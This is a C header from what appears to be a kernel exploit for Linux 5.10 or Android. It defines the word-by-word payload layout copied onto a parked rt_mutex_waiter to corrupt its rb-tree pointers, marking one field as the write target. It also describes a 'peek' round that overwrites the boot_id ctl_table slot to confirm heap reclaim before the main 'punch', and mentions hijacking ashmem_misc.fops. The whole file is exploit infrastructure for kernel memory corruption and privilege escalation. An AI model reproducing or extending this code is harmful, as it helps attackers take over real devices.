#pragma once

/*
 * Shared layout for the 16-word stamp payload handed from the 64-bit
 * orchestrator (api.c) to the exp64 stage over an inherited memfd.
 *
 * Both sides must agree on every index: main.c fills the buffer, and
 * exp64/stack.c copies word k onto the parked rt_mutex_waiter at +8*k.
 * Keeping the enum here removes the old cross-file magic indices.
 */

#define EXP_BUFFER_BYTES 256
#define EXP_BUFFER_WORDS (EXP_BUFFER_BYTES / sizeof(uint64_t))

/* Word index -> rt_mutex_waiter field (v5.10 layout, waiter+8*index).
 *
 * MRX: the buffer carries TWO payloads.  Words 0..9 = the PUNCH (unchanged).
 * Words 16..25 = a PEEK payload consumed by round 1 (see exp64/main.c):
 * same shape, but the writes land only in the boot_id ctl_table slot (known
 * owner) and in our own page, and the subsequent /proc/sys/kernel/random/
 * boot_id read witnesses q0/q1 from words 26/27.  A zero-page reclaim miss
 * is therefore detected BEFORE the punch, which is what previously hijacked
 * ashmem_misc.fops to a zero table (ENOTTY, dead boot). */
#define EXP_BUF_PEEK_OFF 16
#define EXP_W_PEEK_Q0 26 /* expected boot_id qword0 (sentinel) */
#define EXP_W_PEEK_Q1 27 /* expected boot_id qword1 (.read slot) */
#define EXP_W_PEEK_FLAG 28 /* nonzero -> run the peek round first */
enum {
  EXP_W_TREE_PC = 0,    /* tree_entry.__rb_parent_color (parent, RED) */
  EXP_W_TREE_RIGHT = 1, /* tree_entry.rb_right */
  EXP_W_TREE_LEFT = 2,  /* tree_entry.rb_left  = WRITE TARGET */
  EXP_W_PI_TREE_PC = 3,
  EXP_W_PI_TREE_RIGHT = 4,
  EXP_W_PI_TREE_LEFT = 5,
  EXP_W_TASK = 6,    /* waiter->task */
  EXP_W_LOCK = 7,    /* waiter->lock */
  EXP_W_PI_PRIO = 8, /* overwritten with task->prio by the chain walk */
  EXP_W_PI_DEADLINE = 9,
};
